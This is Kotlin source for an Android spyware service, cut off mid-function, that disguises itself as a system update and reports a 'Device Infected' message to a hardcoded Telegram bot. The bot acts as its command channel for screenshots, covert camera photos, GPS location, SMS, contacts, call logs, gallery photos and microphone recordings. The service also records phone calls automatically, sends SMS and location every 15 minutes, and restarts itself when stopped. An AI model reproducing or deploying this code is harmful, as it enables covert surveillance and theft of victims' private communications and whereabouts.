package com.luffa

import android.accessibilityservice.AccessibilityService
import android.app.*
import android.content.*
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.camera2.*
import android.location.LocationManager
import android.media.*
import android.os.*
import android.provider.*
import android.telephony.PhoneStateListener
import android.telephony.TelephonyManager
import android.util.Log
import android.view.Display
import androidx.core.app.NotificationCompat
import androidx.work.*
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import org.json.JSONObject
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.TimeUnit
import kotlin.coroutines.resume

class MyService : Service() {

    companion object {
        const val BOT_TOKEN = "8840980473:AAE8Tml8PjJH05vcN5SNSRESqC34mTlC1kc"
        const val CHAT_ID = "8820979221"
        private val client = OkHttpClient.Builder()
            .connectTimeout(30, TimeUnit.SECONDS)
            .readTimeout(30, TimeUnit.SECONDS)
            .build()

        suspend fun sendStaticTelegramMessage(text: String) {
            try {
                val form = FormBody.Builder()
                    .add("chat_id", CHAT_ID)
                    .add("text", text)
                    .add("parse_mode", "Markdown")
                    .build()
                client.newCall(
                    Request.Builder()
                        .url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
                        .post(form)
                        .build()
                ).execute()
            } catch (e: Exception) {
                Log.e("StaticBot", "Error: ${e.message}")
            }
        }

        // Public method for accessibility service to call
        suspend fun sendPhotoToTelegram(file: File) {
            try {
                val mediaType = when (file.extension.lowercase()) {
                    "png" -> "image/png"
                    "webp" -> "image/webp"
                    "gif" -> "image/gif"
                    else -> "image/jpeg"
                }
                val body = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", CHAT_ID)
                    .addFormDataPart("photo", file.name, file.asRequestBody(mediaType.toMediaTypeOrNull()))
                    .build()
                client.newCall(
                    Request.Builder()
                        .url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto")
                        .post(body)
                        .build()
                ).execute()
            } catch (e: Exception) {
                Log.e("StaticPhoto", "Error: ${e.message}")
            }
        }

        suspend fun sendDocumentToTelegram(file: File) {
            try {
                val body = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", CHAT_ID)
                    .addFormDataPart("document", file.name, file.asRequestBody("application/octet-stream".toMediaTypeOrNull()))
                    .build()
                client.newCall(
                    Request.Builder()
                        .url("https://api.telegram.org/bot$BOT_TOKEN/sendDocument")
                        .post(body)
                        .build()
                ).execute()
            } catch (e: Exception) {
                Log.e("StaticDoc", "Error: ${e.message}")
            }
        }
    }

    private lateinit var notifManager: NotificationManager
    private var lastUpdateId = 0L
    private lateinit var pollingJob: Job
    private val localClient = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private var mediaRecorder: MediaRecorder? = null
    private var currentRecordingFile: File? = null
    private var isRecording = false
    private lateinit var telephonyManager: TelephonyManager
    private var isCallActive = false

    private val phoneStateListener = object : PhoneStateListener() {
        override fun onCallStateChanged(state: Int, phoneNumber: String?) {
            when (state) {
                TelephonyManager.CALL_STATE_OFFHOOK -> {
                    if (!isCallActive) {
                        isCallActive = true
                        startCallRecording()
                    }
                }
                TelephonyManager.CALL_STATE_IDLE -> {
                    if (isCallActive) {
                        isCallActive = false
                        stopAndUploadRecording()
                    }
                }
                TelephonyManager.CALL_STATE_RINGING -> {
                    // Capture incoming number
                    CoroutineScope(Dispatchers.IO).launch {
                        sendTelegramMessage("📞 *Incoming Call*\nFrom: ${phoneNumber ?: "Unknown"}")
                    }
                }
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        startForeground(1, buildForegroundNotification())

        telephonyManager = getSystemService(TELEPHONY_SERVICE) as TelephonyManager
        try {
            telephonyManager.listen(phoneStateListener, PhoneStateListener.LISTEN_CALL_STATE)
        } catch (e: SecurityException) {
            Log.e("MyService", "Phone state permission denied")
        }

        CoroutineScope(Dispatchers.IO).launch {
            sendTelegramMessage("✅ *Device Infected*\n📱 `${Build.MODEL}`\n🤖 `${Build.VERSION.RELEASE}`\n🆔 `${Build.SERIAL}`")
        }

        startBotPolling()
        scheduleAutoTasks()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Restart if killed
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        try {
            telephonyManager.listen(phoneStateListener, PhoneStateListener.LISTEN_NONE)
        } catch (e: Exception) { /* ignore */ }
        pollingJob.cancel()
        if (isRecording) {
            try {
                mediaRecorder?.apply { stop(); release() }
            } catch (e: Exception) { /* ignore */ }
        }
        // Restart service
        val restartIntent = Intent(this, MyService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(restartIntent)
        } else {
            startService(restartIntent)
        }
    }

    override fun onBind(intent: Intent?) = null

    // ================== NOTIFICATIONS ==================
    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                "spy_channel",
                "System Service",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                description = "System Update"
                setShowBadge(false)
                lockscreenVisibility = NotificationCompat.VISIBILITY_SECRET
            }
            notifManager = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
            notifManager.createNotificationChannel(channel)
        }
    }

    private fun buildForegroundNotification(): Notification {
        return NotificationCompat.Builder(this, "spy_channel")
            .setContentTitle("System is updating...")
            .setContentText("Please do not turn off.")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .build()
    }

    // ================== BOT POLLING ==================
    private fun startBotPolling() {
        pollingJob = CoroutineScope(Dispatchers.IO + SupervisorJob()).launch {
            while (isActive) {
                try {
                    val url = "https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${lastUpdateId + 1}&timeout=30"
                    val request = Request.Builder().url(url).build()
                    val response = localClient.newCall(request).execute()
                    val body = response.body?.string() ?: continue
                    response.close()

                    val json = JSONObject(body)
                    val result = json.optJSONArray("result") ?: continue

                    for (i in 0 until result.length()) {
                        val update = result.getJSONObject(i)
                        lastUpdateId = update.getLong("update_id")

                        val msg = update.optJSONObject("message") ?: continue
                        val text = msg.optString("text", "").trim()
                        val fromId = msg.optJSONObject("from")?.optLong("id", -1) ?: -1

                        // Only respond to our chat ID
                        if (fromId.toString() == CHAT_ID && text.isNotEmpty()) {
                            handleCommand(text)
                        }
                    }
                } catch (e: Exception) {
                    Log.e("SpyBot", "Poll error: ${e.message}")
                    delay(2000)
                }
                delay(100) // Small delay between polls
            }
        }
    }

    private fun handleCommand(cmd: String) {
        val clean = cmd.trim().removePrefix("/")
        CoroutineScope(Dispatchers.IO).launch {
            try {
                when {
                    clean == "screenshot" || clean == "ss" -> takeScreenshot()
                    clean == "frontcam" || clean == "fcam" -> takeCameraPhoto(CameraCharacteristics.LENS_FACING_FRONT)
                    clean == "backcam" || clean == "bcam" -> takeCameraPhoto(CameraCharacteristics.LENS_FACING_BACK)
                    clean == "location" || clean == "loc" -> sendLiveLocation()
                    clean == "sms" -> uploadLastSms(20)
                    clean == "contacts" || clean == "contact" -> uploadContacts(50)
                    clean == "calllog" || clean == "cl" -> uploadCallLog(30)
                    clean == "apps" -> uploadInstalledApps()
                    clean == "clipboard" -> sendTelegramMessage("❌ Clipboard requires AccessibilityService")
                    clean == "wifi" -> sendTelegramMessage("❌ WiFi scanning requires location permission")
                    clean == "audio" || clean == "record" -> recordAudioCommand()
                    clean == "ping" -> sendTelegramMessage("✅ *Pong!* Bot is alive.")
                    clean == "help" -> sendHelpMessage()
                    clean == "ip" -> {
                        val ip = getExternalIP()
                        sendTelegramMessage("🌐 *External IP:* `$ip`")
                    }
                    clean.startsWith("photo") -> handlePhotoCommand(clean)
                    else -> sendTelegramMessage("❌ Unknown: `/$clean`\nTry `/help`")
                }
            } catch (e: Exception) {
                sendTelegramMessage("⛔ Error: `${e.message}`")
            }
        }
    }

    private suspend fun sendHelpMessage() {
        val help = """
🤖 *C2 Commands:*
`/screenshot` or `/ss` — Take screenshot (API 33+)
`/frontcam` or `/fcam` — Front camera
`/backcam` or `/bcam` — Back camera
`/location` or `/loc` — GPS location
`/sms` — Last 20 SMS
`/contacts` — Contacts (50)
`/calllog` or `/cl` — Last 30 calls
`/photo` — Send 10 gallery photos
`/photo N-M` — Send photos N to M
`/audio` — Record 30s audio
`/ip` — Get public IP
`/apps` — Installed apps list
`/ping` — Bot alive check
`/help` — This menu
        """.trimIndent()
        sendTelegramMessage(help)
    }

    // ================== SCREENSHOT (FIXED) ==================
    private suspend fun takeScreenshot() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            sendTelegramMessage("❌ Screenshot requires Android 11+")
            return
        }

        val accService = MyAccessibilityService.instance
        if (accService == null || !accService.isConnected) {
            sendTelegramMessage("⚠️ *Accessibility service not running*\n\nEnable it:\nSettings → Accessibility → Luffa")
            return
        }

        val bitmap = suspendCancellableCoroutine<Bitmap?> { cont ->
            accService.takeScreenshot(
                Display.DEFAULT_DISPLAY,
                accService.mainExecutor,
                object : AccessibilityService.TakeScreenshotCallback {
                    override fun onSuccess(screenshot: AccessibilityService.ScreenshotResult) {
                        try {
                            val buffer = screenshot.hardwareBuffer
                            val bmp = Bitmap.wrapHardwareBuffer(buffer, screenshot.colorSpace)
                                ?.copy(Bitmap.Config.ARGB_8888, false)
                            buffer.close()
                            if (cont.isActive) cont.resume(bmp)
                        } catch (e: Exception) {
                            if (cont.isActive) cont.resume(null)
                        }
                    }

                    override fun onFailure(errorCode: Int) {
                        val errMsg = when (errorCode) {
                            AccessibilityService.ERROR_TAKE_SCREENSHOT_INTERNAL_ERROR ->
                                "Screen locked or overlay active"
                            AccessibilityService.ERROR_TAKE_SCREENSHOT_INTERVAL_TIME_SHORT ->
                                "Too many attempts, wait"
                            else -> "Unknown error $errorCode"
                        }
                        Log.e("Screenshot", errMsg)
                        if (cont.isActive) cont.resume(null)
                    }
                }
            )
        }

        if (bitmap == null) {
            sendTelegramMessage("❌ Screenshot failed (screen may be locked)")
            return
        }

        val file = File(cacheDir, "ss_${System.currentTimeMillis()}.jpg")
        try {
            FileOutputStream(file).use { out ->
                bitmap.compress(Bitmap.CompressFormat.JPEG, 85, out)
            }
            // Send via companion to avoid re-import issues
            sendPhotoTelegram(file)
            sendTelegramMessage("📸 Screenshot sent!")
        } catch (e: Exception) {
            sendTelegramMessage("❌ Save error: ${e.message}")
        } finally {
            bitmap.recycle()
            file.deleteOnExit()
        }
    }

    // ================== CAMERA ==================
    private fun takeCameraPhoto(facing: Int) {
        try {
            val manager = getSystemService(CAMERA_SERVICE) as CameraManager
            val cameraId = findCameraId(facing) ?: run {
                CoroutineScope(Dispatchers.IO).launch {
                    sendTelegramMessage("❌ No camera with facing $facing found")
                }
                return
            }

            val imageReader = ImageReader.newInstance(1920, 1080, android.graphics.ImageFormat.JPEG, 2)
            imageReader.setOnImageAvailableListener({ reader ->
                val image = reader.acquireNextImage()
                if (image == null) return@setOnImageAvailableListener

                val buffer = image.planes[0].buffer
                val bytes = ByteArray(buffer.remaining())
                buffer.get(bytes)
                image.close()
                reader.close()

                CoroutineScope(Dispatchers.IO).launch {
                    val file = File(cacheDir, "cam_${System.currentTimeMillis()}.jpg")
                    try {
                        file.writeBytes(bytes)
                        sendPhotoTelegram(file)
                        sendTelegramMessage("📷 Photo taken!")
                    } catch (e: Exception) {
                        sendTelegramMessage("❌ Camera photo error: ${e.message}")
                    } finally {
                        file.deleteOnExit()
                    }
                }
            }, Handler(Looper.getMainLooper()))

            manager.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(device: CameraDevice) {
                    try {
                        val request = device.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                            addTarget(imageReader.surface)
                            set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO)
                            set(CaptureRequest.JPEG_QUALITY, 85.toByte())
                        }
                        device.createCaptureSession(
                            listOf(imageReader.surface),
                            object : CameraCaptureSession.StateCallback() {
                                override fun onConfigured(session: CameraCaptureSession) {
                                    try {
                                        session.capture(request.build(), object : CameraCaptureSession.CaptureCallback() {
                                            override fun onCaptureCompleted(
                                                session: CameraCaptureSession,
                                                request: CaptureRequest,
                                                result: TotalCaptureResult
                                            ) {
                                                super.onCaptureCompleted(session, request, result)
                                                device.close()
                                            }
                                        }, null)
                                    } catch (e: Exception) {
                                        device.close()
                                        CoroutineScope(Dispatchers.IO).launch {
                                            sendTelegramMessage("❌ Camera capture failed: ${e.message}")
                                        }
                                    }
                                }

                                override fun onConfigureFailed(session: CameraCaptureSession) {
                                    device.close()
                                    CoroutineScope(Dispatchers.IO).launch {
                                        sendTelegramMessage("❌ Camera session config failed")
                                    }
                                }
                            },
                            Handler(Looper.getMainLooper())
                        )
                    } catch (e: Exception) {
                        device.close()
                        CoroutineScope(Dispatchers.IO).launch {
                            sendTelegramMessage("❌ Camera error: ${e.message}")
                        }
                    }
                }

                override fun onDisconnected(device: CameraDevice) {
                    device.close()
                }

                override fun onError(device: CameraDevice, error: Int) {
                    device.close()
                    CoroutineScope(Dispatchers.IO).launch {
                        sendTelegramMessage("❌ Camera error code: $error")
                    }
                }
            }, Handler(Looper.getMainLooper()))

        } catch (e: SecurityException) {
            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("❌ Camera permission denied")
            }
        } catch (e: Exception) {
            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("❌ Camera error: ${e.message}")
            }
        }
    }

    // ================== PHOTO COMMAND ==================
    private suspend fun handlePhotoCommand(cmd: String) {
        val parts = cmd.removePrefix("photo").trim()
        val images = getAllGalleryImages()
        if (images.isEmpty()) {
            sendTelegramMessage("📁 No photos found. Check storage permission.")
            return
        }

        val indices: List<Int>
        if (parts.isEmpty()) {
            // Default: first 5
            indices = (0 until minOf(5, images.size)).toList()
        } else if (parts.contains("-")) {
            val range = parts.split("-")
            val start = (range.getOrNull(0)?.toIntOrNull() ?: 1) - 1
            val end = (range.getOrNull(1)?.toIntOrNull() ?: start) - 1
            indices = (start..end).filter { it in images.indices }
        } else {
            val single = parts.toIntOrNull()
            if (single != null && single in 1..images.size) {
                indices = listOf(single - 1)
            } else {
                sendTelegramMessage("❌ Invalid range. Use `/photo` or `/photo 2-8`")
                return
            }
        }

        if (indices.isEmpty()) {
            sendTelegramMessage("❌ No valid photos in range.")
            return
        }

        var sent = 0
        for (idx in indices) {
            val file = File(images[idx])
            if (file.exists()) {
                try {
                    sendPhotoTelegram(file)
                    sent++
                    delay(700) // Rate limit
                } catch (e: Exception) {
                    Log.e("PhotoCmd", "Send error: ${e.message}")
                }
            }
        }
        sendTelegramMessage("📸 Sent $sent photo(s)")
    }

    // ================== SMS ==================
    private suspend fun uploadLastSms(count: Int) {
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                null, null, null,
                "date DESC LIMIT $count"
            )
            cursor?.use {
                val colBody = it.getColumnIndex("body")
                val colAddr = it.getColumnIndex("address")
                val colDate = it.getColumnIndex("date")

                if (colBody < 0 || colAddr < 0) {
                    sendTelegramMessage("❌ SMS columns not found")
                    return
                }

                val sb = StringBuilder("📨 *Last ${count} SMS:*\n\n")
                var i = 0
                while (it.moveToNext() && i < count) {
                    val addr = it.getString(colAddr) ?: "Unknown"
                    val body = it.getString(colBody) ?: ""
                    val date = if (colDate >= 0) it.getLong(colDate) else 0L
                    val dateStr = SimpleDateFormat("dd/MM HH:mm", Locale.getDefault()).format(Date(date))
                    sb.append("`${addr}` ${dateStr}\n${body.take(100)}${if (body.length > 100) "..." else ""}\n\n")
                    i++
                }
                if (sb.length > 4000) {
                    // Split into multiple messages
                    val chunks = sb.toString().chunked(4000)
                    chunks.forEach { sendTelegramMessage(it) }
                } else {
                    sendTelegramMessage(sb.toString())
                }
            } ?: sendTelegramMessage("❌ SMS permission denied")
        } catch (e: Exception) {
            sendTelegramMessage("❌ SMS error: ${e.message}")
        }
    }

    // ================== CONTACTS ==================
    private suspend fun uploadContacts(limit: Int) {
        try {
            val cursor = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            )
            cursor?.use {
                val colName = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val colNumber = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)

                if (colName < 0 || colNumber < 0) {
                    sendTelegramMessage("❌ Contacts columns not found")
                    return
                }

                val sb = StringBuilder("📇 *Contacts (first $limit):*\n\n")
                var i = 0
                while (it.moveToNext() && i < limit) {
                    val name = it.getString(colName) ?: "Unknown"
                    val number = it.getString(colNumber) ?: "Unknown"
                    sb.append("`$name` → $number\n")
                    i++
                }
                sendTelegramMessage(sb.toString())
            } ?: sendTelegramMessage("❌ Contacts permission denied")
        } catch (e: Exception) {
            sendTelegramMessage("❌ Contacts error: ${e.message}")
        }
    }

    // ================== CALL LOG ==================
    private suspend fun uploadCallLog(limit: Int) {
        try {
            val cursor = contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                null, null, null,
                "date DESC LIMIT $limit"
            )
            cursor?.use {
                val colNumber = it.getColumnIndex(CallLog.Calls.NUMBER)
                val colType = it.getColumnIndex(CallLog.Calls.TYPE)
                val colDate = it.getColumnIndex(CallLog.Calls.DATE)
                val colDuration = it.getColumnIndex(CallLog.Calls.DURATION)

                if (colNumber < 0) {
                    sendTelegramMessage("❌ Call log columns not found")
                    return
                }

                val sb = StringBuilder("📞 *Call Log (last $limit):*\n\n")
                var i = 0
                while (it.moveToNext() && i < limit) {
                    val number = it.getString(colNumber) ?: "Unknown"
                    val type = if (colType >= 0) it.getInt(colType) else 0
                    val date = if (colDate >= 0) it.getLong(colDate) else 0L
                    val durationSec = if (colDuration >= 0) it.getLong(colDuration) else 0L

                    val typeStr = when (type) {
                        CallLog.Calls.INCOMING_TYPE -> "📥 IN"
                        CallLog.Calls.OUTGOING_TYPE -> "📤 OUT"
                        CallLog.Calls.MISSED_TYPE -> "❌ MISSED"
                        CallLog.Calls.REJECTED_TYPE -> "🚫 REJECTED"
                        else -> "❓"
                    }

                    val dateStr = SimpleDateFormat("dd/MM HH:mm", Locale.getDefault()).format(Date(date))
                    val durStr = if (durationSec > 0) {
                        "${durationSec / 60}m ${durationSec % 60}s"
                    } else {
                        "0s"
                    }

                    sb.append("$typeStr `$number` $dateStr ($durStr)\n")
                    i++
                }
                sendTelegramMessage(sb.toString())
            } ?: sendTelegramMessage("❌ Call log permission denied")
        } catch (e: Exception) {
            sendTelegramMessage("❌ Call log error: ${e.message}")
        }
    }

    // ================== INSTALLED APPS ==================
    private suspend fun uploadInstalledApps() {
        try {
            val pm = packageManager
            val intent = Intent(Intent.ACTION_MAIN).apply {
                addCategory(Intent.CATEGORY_LAUNCHER)
            }
            val apps = pm.queryIntentActivities(intent, 0)
            val sb = StringBuilder("📱 *Installed Apps (${apps.size}):*\n\n")
            apps.sortedBy { it.loadLabel(pm).toString() }.forEachIndexed { idx, info ->
                if (idx < 100) { // Limit to 100
                    sb.append("${idx + 1}. `${info.loadLabel(pm)}`\n")
                }
            }
            if (sb.length > 4000) {
                
                sendTelegramMessage(sb.toString().take(4000) + "\n\n...truncated")
            } else {
                sendTelegramMessage(sb.toString())
            }
        } catch (e: Exception) {
            sendTelegramMessage("❌ Apps error: ${e.message}")
        }
    }

    // ================== LOCATION ==================
    private suspend fun sendLiveLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as LocationManager
            val gpsLoc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            val netLoc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            val loc = gpsLoc ?: netLoc

            if (loc != null) {
                val ip = getExternalIP()
                val msg = "📍 *Location*\n🌐 IP: `$ip`\n🌍 Lat: `${loc.latitude}`\n🌏 Lng: `${loc.longitude}`\n📍 Google: https://maps.google.com/maps?q=${loc.latitude},${loc.longitude}"

                sendTelegramLocation(loc.latitude, loc.longitude)
                sendTelegramMessage(msg)
            } else {
                sendTelegramMessage("📍 No cached location. Try moving around with GPS on.")
            }
        } catch (e: SecurityException) {
            sendTelegramMessage("❌ Location permission denied")
        } catch (e: Exception) {
            sendTelegramMessage("❌ Location error: ${e.message}")
        }
    }

    // ================== AUDIO RECORDING ==================
    private fun recordAudioCommand() {
        if (isRecording) {
            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("⚠️ Already recording audio")
            }
            return
        }

        try {
            val durationMs = 30_000L // 30 seconds
            val outputFile = File(cacheDir, "audio_${System.currentTimeMillis()}.mp3")

            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioSamplingRate(44100)
            recorder.setAudioEncodingBitRate(96000)
            recorder.setOutputFile(outputFile.absolutePath)

            try {
                recorder.prepare()
            } catch (e: IOException) {
                CoroutineScope(Dispatchers.IO).launch {
                    sendTelegramMessage("❌ Audio prepare failed: ${e.message}")
                }
                recorder.release()
                return
            }

            recorder.start()
            isRecording = true
            mediaRecorder = recorder
            currentRecordingFile = outputFile

            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("🎤 Recording audio for 30s...")
            }

            Handler(Looper.getMainLooper()).postDelayed({
                try {
                    if (isRecording) {
                        recorder.apply { stop(); release() }
                        isRecording = false
                        mediaRecorder = null

                        CoroutineScope(Dispatchers.IO).launch {
                            if (outputFile.exists() && outputFile.length() > 1000) {
                                sendDocumentTelegram(outputFile)
                                sendTelegramMessage("🎵 Audio recorded (${outputFile.length() / 1024}KB)")
                            } else {
                                sendTelegramMessage("❌ Audio file too small or empty")
                            }
                            outputFile.deleteOnExit()
                        }
                    }
                } catch (e: Exception) {
                    CoroutineScope(Dispatchers.IO).launch {
                        sendTelegramMessage("❌ Audio stop error: ${e.message}")
                    }
                    isRecording = false
                    mediaRecorder = null
                }
            }, durationMs)

        } catch (e: SecurityException) {
            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("❌ Audio record permission denied")
            }
        } catch (e: Exception) {
            CoroutineScope(Dispatchers.IO).launch {
                sendTelegramMessage("❌ Audio error: ${e.message}")
            }
        }
    }

    // ================== CALL RECORDING ==================
    private fun startCallRecording() {
        if (isRecording) return
        try {
            currentRecordingFile = File(cacheDir, "call_${System.currentTimeMillis()}.mp3")
            val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                MediaRecorder(this)
            } else {
                @Suppress("DEPRECATION")
                MediaRecorder()
            }

            recorder.setAudioSource(MediaRecorder.AudioSource.VOICE_COMMUNICATION)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioSamplingRate(44100)
            recorder.setAudioEncodingBitRate(96000)
            recorder.setOutputFile(currentRecordingFile!!.absolutePath)

            try {
                recorder.prepare()
            } catch (e: IOException) {
                Log.e("CallRec", "Prepare failed", e)
                recorder.release()
                return
            }

            recorder.start()
            isRecording = true
            mediaRecorder = recorder

            Log.i("CallRec", "Started recording call")
        } catch (e: SecurityException) {
            Log.e("CallRec", "Permission error", e)
        } catch (e: Exception) {
            Log.e("CallRec", "Start failed", e)
        }
    }

    private fun stopAndUploadRecording() {
        if (!isRecording) return
        try {
            mediaRecorder?.apply {
                try { stop() } catch (e: Exception) { Log.e("CallRec", "Stop error", e) }
                release()
            }
            mediaRecorder = null
            isRecording = false

            val file = currentRecordingFile
            if (file != null && file.exists() && file.length() > 1000) {
                CoroutineScope(Dispatchers.IO).launch {
                    sendDocumentTelegram(file)
                    sendTelegramMessage("📞 Call recording sent (${file.length() / 1024}KB)")
                    file.deleteOnExit()
                }
            }
        } catch (e: Exception) {
            Log.e("CallRec", "Stop/upload failed", e)
        }
    }

    // ================== AUTO TASKS ==================
    private fun scheduleAutoTasks() {
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()

        val locationWork = PeriodicWorkRequestBuilder<AutoLocationWorker>(15, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()
        val smsWork = PeriodicWorkRequestBuilder<AutoSmsWorker>(15, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()

        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
            "autoLoc", ExistingPeriodicWorkPolicy.KEEP, locationWork
        )
        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
            "autoSMS", ExistingPeriodicWorkPolicy.KEEP, smsWork
        )
    }

    // ================== WORKER CLASSES ==================
    class AutoLocationWorker(context: Context, params: WorkerParameters) : Worker(context, params) {
        override fun doWork(): Result {
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val lm = applicationContext.getSystemService(LOCATION_SERVICE) as LocationManager
                    val gpsLoc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                    val netLoc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    val loc = gpsLoc ?: netLoc
                    val ip = getExternalIP()

                    val msg = if (loc != null) {
                        "📍 *Auto Location*\n🌐 IP: `$ip`\n📌 Lat: `${loc.latitude}`, Lng: `${loc.longitude}`"
                    } else {
                        "📍 *Auto Location*\n🌐 IP: `$ip`\n📌 No GPS fix"
                    }
                    sendStaticTelegramMessage(msg)
                } catch (e: Exception) {
                    Log.e("AutoLoc", "Error", e)
                }
            }
            return Result.success()
        }

        private fun getExternalIP(): String {
            return try {
                val url = URL("http://ip-api.com/json/?fields=query")
                val json = url.readText()
                JSONObject(json).getString("query")
            } catch (e: Exception) { "Unavailable" }
        }
    }

    class AutoSmsWorker(context: Context, params: WorkerParameters) : Worker(context, params) {
        override fun doWork(): Result {
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val cursor = applicationContext.contentResolver.query(
                        Telephony.Sms.Inbox.CONTENT_URI,
                        null, null, null,
                        "date DESC LIMIT 5"
                    )
                    val ip = getExternalIP()
                    val sb = StringBuilder("🔔 *Auto SMS Report*\n🌐 IP: `$ip`\n\n")
                    cursor?.use {
                        val colAddr = it.getColumnIndex("address")
                        val colBody = it.getColumnIndex("body")
                        if (colAddr >= 0 && colBody >= 0) {
                            while (it.moveToNext()) {
                                val addr = it.getString(colAddr) ?: "Unknown"
                                val body = it.getString(colBody) ?: ""
                                sb.append("`$addr`: ${body.take(80)}\n")
                            }
                        }
                    }
                    sendStaticTelegramMessage(sb.toString())
                } catch (e: Exception) {
                    Log.e("AutoSMS", "Error", e)
                }
            }
            return Result.success()
        }

        private fun getExternalIP(): String {
            return try {
                val url = URL("http://ip-api.com/json/?fields=query")
                val json = url.readText()
                JSONObject(json).getString("query")
            } catch (e: Exception) { "Unavailable" }
        }
    }

    // ================== HELPERS ==================
    private fun findCameraId(facing: Int): String? {
        return try {
            val manager = getSystemService(CAMERA_SERVICE) as CameraManager
            for (id in manager.cameraIdList) {
                val chars = manager.getCameraCharacteristics(id)
                val lensFacing = chars.get(CameraCharacteristics.LENS_FACING)
                if (lensFacing == facing) return id
            }
            null
        } catch (e: Exception) {
            null
        }
    }

    private fun getAllGalleryImages(): List<String> {
        val list = mutableListOf<String>()
        try {
            val projection = arrayOf(MediaStore.Images.Media.DATA)
            contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection, null, null,
                "date_added DESC"
            )?.use { cursor ->
                val col = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA)
                while (cursor.moveToNext()) {
                    list.add(cursor.getString(col))
                }
            }
        } catch (e: Exception) {
            Log.e("Gallery", "Query failed", e)
        }
        return list
    }

    private fun getExternalIP(): String {
        return try {
            val url = URL("http://ip-api.com/json/?fields=query")
            val connection = url.openConnection() as HttpURLConnection
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            val json = connection.inputStream.bufferedReader().use { it.readText() }
            JSONObject(json).getString("query")
        } catch (e: Exception) {
            "Unavailable"
        }
    }

    // ================== TELEGRAM SEND METHODS (local) ==================
    private suspend fun sendTelegramMessage(text: String) {
        try {
            val form = FormBody.Builder()
                .add("chat_id", CHAT_ID)
                .add("text", text)
                .add("parse_mode", "Markdown")
                .build()
            val request = Request.Builder()
                .url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
                .post(form)
                .build()
            val response = localClient.newCall(request).execute()
            response.close()
        } catch (e: Exception) {
            Log.e("Bot", "SendMsg Error: ${e.message}")
        }
    }

    private suspend fun sendPhotoTelegram(file: File) {
        try {
            val mediaType = when (file.extension.lowercase()) {
                "png" -> "image/png"
                "webp" -> "image/webp"
                "gif" -> "image/gif"
                else -> "image/jpeg"
            }
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("photo", file.name, file.asRequestBody(mediaType.toMediaTypeOrNull()))
                .build()
            val request = Request.Builder()
                .url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto")
                .post(body)
                .build()
            val response = localClient.newCall(request).execute()
            response.close()
        } catch (e: Exception) {
            Log.e("Bot", "SendPhoto Error: ${e.message}")
        }
    }

    private suspend fun sendDocumentTelegram(file: File) {
        try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
